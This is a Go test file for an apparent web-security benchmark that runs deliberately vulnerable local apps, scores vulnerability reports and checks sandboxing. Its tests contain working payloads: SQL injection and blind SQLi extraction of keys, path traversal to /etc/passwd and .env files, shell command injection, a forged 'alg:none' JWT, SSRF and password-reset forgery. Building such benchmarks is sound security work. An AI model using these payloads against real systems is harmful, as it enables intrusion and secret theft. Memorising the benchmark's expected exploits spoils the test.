package bench

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
	"time"
)

type client struct {
	t     *testing.T
	base  string
	token string
	h     http.Header
	c     *http.Client
}

var testHost int64 = 61000

func start(t *testing.T, id string) (*client, *Instance, map[string]string) {
	t.Helper()
	tg, ok := Get(id)
	if !ok {
		t.Fatal("no target " + id)
	}
	sec := tg.NewSecrets()
	testHost++
	in, err := Start(tg, HostFor(testHost), sec, nil)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(in.Close)
	jar, _ := cookiejar.New(nil)
	return &client{t: t, base: "http://" + in.Addr, h: http.Header{}, c: &http.Client{Jar: jar, Timeout: 20 * time.Second}}, in, sec
}

func (c *client) do(method, path, ctype, body string) string {
	c.t.Helper()
	r, err := http.NewRequest(method, c.base+path, strings.NewReader(body))
	if err != nil {
		c.t.Fatal(err)
	}
	for k, v := range c.h {
		r.Header[k] = v
	}
	if c.token != "" {
		r.Header.Set("Authorization", "Bearer "+c.token)
	}
	if ctype != "" {
		r.Header.Set("Content-Type", ctype)
	}
	res, err := c.c.Do(r)
	if err != nil {
		c.t.Fatal(err)
	}
	defer res.Body.Close()
	b, _ := io.ReadAll(res.Body)
	return string(b)
}
func (c *client) get(p string) string { return c.do("GET", p, "", "") }
func (c *client) json(method, p string, v any) string {
	b, _ := json.Marshal(v)
	return c.do(method, p, "application/json", string(b))
}
func (c *client) login(v map[string]string) {
	var a struct{ Token string }
	_ = json.Unmarshal([]byte(c.json("POST", "/api/login", v)), &a)
	if a.Token == "" {
		c.t.Fatal("no token")
	}
	c.token = a.Token
}

func wantHits(t *testing.T, in *Instance, ids ...string) {
	t.Helper()
	h := in.Hits()
	if len(h) != len(ids) {
		t.Fatalf("hits %v, want %v", h, ids)
	}
	for _, x := range ids {
		if _, ok := h[x]; !ok {
			t.Fatalf("%s not noticed: %v", x, h)
		}
	}
}

func TestShop(t *testing.T) {
	c, in, sec := start(t, "corner-shop")
	for _, p := range []string{"/", "/robots.txt", "/search?q=tea", "/downloads", "/download?file=terms.txt", "/login"} {
		c.get(p)
	}
	c.do("POST", "/login", "application/x-www-form-urlencoded", "username=guest&password=guest")
	acc := c.get("/account")
	m := regexp.MustCompile(`no=(\d+)`).FindAllStringSubmatch(acc, -1)
	if len(m) != 2 {
		t.Fatal(acc)
	}
	for _, x := range m {
		c.get("/invoice?no=" + x[1])
	}
	wantHits(t, in) // normal use gives nothing away

	if got := c.get("/search?q=" + url.QueryEscape("' UNION SELECT email, api_key, id FROM staff--")); !strings.Contains(got, sec["sqli-search"]) {
		t.Fatal(got)
	}
	var n int
	fmt.Sscan(m[0][1], &n)
	for i := 1; i < 15; i++ {
		c.get(fmt.Sprintf("/invoice?no=%d", n-i))
	}
	if !strings.Contains(c.get("/download?file=../../../etc/passwd"), "root:x") || !strings.Contains(c.get("/download?file=../config/app.env"), sec["path-traversal"]) {
		t.Fatal("no traversal")
	}
	c.get("/old/settings.bak")
	wantHits(t, in, "sqli-search", "idor-invoice", "path-traversal", "exposed-backup")
}

func TestPortal(t *testing.T) {
	c, in, sec := start(t, "staff-portal")
	c.get("/openapi.json")
	c.login(map[string]string{"username": "sam", "password": "sam-2024"})
	c.get("/api/me")
	c.json("PATCH", "/api/me", map[string]any{"phone": "1"})
	c.get("/api/reports/usage")
	c.get("/api/status")
	c.get("/api/admin/audit")
	c.json("POST", "/api/tools/ping", map[string]any{"host": "10.0.0.1"})
	c.json("POST", "/api/preview", map[string]any{"url": c.base})
	wantHits(t, in)

	c.json("PATCH", "/api/me", map[string]any{"plan": "enterprise"})
	c.get("/api/reports/usage")
	c.json("POST", "/api/preview", map[string]any{"url": "http://localhost:9000/v1/secrets"})
	if got := c.json("POST", "/api/tools/ping", map[string]any{"host": "x; id"}); !strings.Contains(got, "uid=1001") {
		t.Fatal(got)
	}
	if got := c.json("POST", "/api/tools/ping", map[string]any{"host": "$(cat /opt/portal/.env)"}); !strings.Contains(got, sec["cmd-ping"]) {
		// ping shows only its second word, so this way needs a separate command
		if got = c.json("POST", "/api/tools/ping", map[string]any{"host": "x | ls -la; cat .env"}); !strings.Contains(got, sec["cmd-ping"]) {
			t.Fatal(got)
		}
	}
	c.token = b64([]byte(`{"alg":"none"}`)) + "." + b64([]byte(`{"sub":"root","role":"admin"}`)) + "."
	c.get("/api/admin/audit")
	wantHits(t, in, "jwt-none", "mass-assignment", "ssrf-preview", "cmd-ping")
}

func TestLedger(t *testing.T) {
	c, in, sec := start(t, "ledger")
	c.login(map[string]string{"email": "rita@ledger.test", "password": "rita-2024"})
	for _, p := range []string{"/openapi.json", "/api/me", "/api/lounge", "/api/mailbox", "/api/partner/statement", "/api/members/check?email=rita@ledger.test"} {
		c.get(p)
	}
	c.json("POST", "/api/transfers", map[string]any{"to": "omar@ledger.test", "amount": 5})
	wantHits(t, in)

	ask := func(cond string) bool {
		return strings.Contains(c.get("/api/members/check?email="+url.QueryEscape("x' OR ("+cond+") -- ")), "true")
	}
	got := ""
	for i := 1; i <= 16; i++ {
		lo, hi := 32, 126
		for lo < hi {
			mid := (lo + hi) / 2
			if ask(fmt.Sprintf("SELECT unicode(substr(partner_key,%d,1)) > %d FROM partners", i, mid)) {
				lo = mid + 1
			} else {
				hi = mid
			}
		}
		got += string(rune(lo))
	}
	if got != sec["blind-sqli"] {
		t.Fatalf("read %q", got)
	}
	wantHits(t, in) // read out bit by bit: only the report can prove it …
	c.h.Set("X-Partner-Key", got)
	c.get("/api/partner/statement") // … or using it
	c.json("POST", "/api/transfers", map[string]any{"to": "omar@ledger.test", "amount": -20000})
	c.get("/api/lounge")
	c.json("POST", "/api/reset/confirm", map[string]any{"token": resetToken("treasurer@ledger.test", time.Now().Add(time.Hour).Unix()), "password": "long-enough"})
	c.login(map[string]string{"email": "treasurer@ledger.test", "password": "long-enough"})
	c.get("/api/me")
	wantHits(t, in, "blind-sqli", "negative-transfer", "reset-token")
}

func TestReopenKeepsTheAddress(t *testing.T) {
	c, in, sec := start(t, "press-office")
	host := strings.Split(in.Addr, ":")[0]
	tg, _ := Get("press-office")
	second, err := Start(tg, host, sec, nil) // the first port is taken
	if err != nil {
		t.Fatal(err)
	}
	addr := second.Addr
	if _, err := Reopen(tg, addr, sec, nil); err == nil {
		t.Fatal("opened twice")
	}
	second.Close()
	in.Close()
	third, err := Reopen(tg, addr, sec, nil)
	if err != nil || third.Addr != addr || addr == strings.TrimPrefix(c.base, "http://") {
		t.Fatal(err, addr)
	}
	third.Close()
}

func TestClean(t *testing.T) {
	c, _, _ := start(t, "press-office")
	if got := c.get("/search?q=" + url.QueryEscape("' OR 1=1--")); !strings.Contains(got, "0 results") {
		t.Fatal(got)
	}
	if got := c.get("/search?q=" + url.QueryEscape("<script>x</script>")); strings.Contains(got, "<script>") {
		t.Fatal(got)
	}
	if got := c.get("/files?name=../kit.txt"); !strings.Contains(got, "no such file") {
		t.Fatal(got)
	}
	if got := c.get("/search?q=market"); !strings.Contains(got, "Summer market") {
		t.Fatal(got)
	}
}

// Injected SQL must not reach the disk of the person running ARCANE.
func TestSQLStaysInMemory(t *testing.T) {
	c, _, _ := start(t, "corner-shop")
	file := filepath.ToSlash(filepath.Join(t.TempDir(), "out.db"))
	for _, q := range []string{
		"'; ATTACH DATABASE '" + file + "' AS x; CREATE TABLE x.a(b); --",
		"'; VACUUM INTO '" + file + "'; --",
		"' UNION SELECT writefile('" + file + "', 'x'), 1, 2 --",
		"' UNION SELECT readfile('" + file + "'), 1, 2 --",
		"' UNION SELECT load_extension('" + file + "'), 1, 2 --",
	} {
		c.get("/search?q=" + url.QueryEscape(q))
	}
	if _, err := os.Stat(file); !os.IsNotExist(err) {
		t.Fatal("a file was written")
	}
	// Even without the check for a second statement nothing can be attached.
	e := &env{}
	defer e.close()
	db, err := newMemDB(e, "CREATE TABLE a(b)")
	if err != nil {
		t.Fatal(err)
	}
	for _, q := range []string{"ATTACH DATABASE '" + file + "' AS x", "VACUUM INTO '" + file + "'"} {
		if _, err := db.conn.ExecContext(bg, q); err == nil {
			t.Fatal("allowed: " + q)
		}
	}
	// A query that never ends is cut off.
	t0 := time.Now()
	_, err = db.query(bg, "SELECT * FROM (WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c) SELECT count(*) FROM c)")
	if err == nil || time.Since(t0) > 6*time.Second {
		t.Fatal(err, time.Since(t0))
	}
	if _, err := db.query(bg, "SELECT 1"); err != nil {
		t.Fatal("database unusable after a cut-off query: ", err)
	}
}

func TestScore(t *testing.T) {
	tg, _ := Get("corner-shop")
	sec := tg.NewSecrets()
	t0 := time.Now()
	res, other := Score(tg.Bugs, sec, map[string]time.Time{"sqli-search": t0.Add(30 * time.Second), "path-traversal": t0.Add(time.Minute)}, t0, []Report{
		{ID: 1, Text: "SQL injection in /search?q="},
		{ID: 2, Text: "IDOR on /invoice"},
		{ID: 3, Text: "I read " + strings.ToLower(sec["exposed-backup"])},
		{ID: 4, Text: "Missing security headers"},
	})
	want := map[string]string{"sqli-search": Proven, "idor-invoice": Claimed, "path-traversal": Exploited, "exposed-backup": Proven}
	for _, r := range res {
		if r.Outcome != want[r.Bug] {
			t.Errorf("%s: %s", r.Bug, r.Outcome)
		}
	}
	if len(other) != 1 || other[0] != 4 || res[0].Seconds != 30 {
		t.Error(other, res)
	}
	if p := Percent(res); p != 70 { // 2 + 1 + half of 1, of 5
		t.Error(p)
	}
	if Percent(nil) != -1 {
		t.Error("clean target")
	}
}

func TestSecretsAreNotInTheCatalog(t *testing.T) {
	b, err := json.Marshal(Targets())
	if err != nil || bytes.Contains(b, []byte("Goal")) || !bytes.Contains(b, []byte("sqli-search")) {
		t.Fatal(string(b), err)
	}
	seen := map[string]bool{}
	for i := int64(0); i < 62000; i++ {
		h := HostFor(i)
		if seen[h] {
			t.Fatal("same address twice: " + h)
		}
		seen[h] = true
	}
}
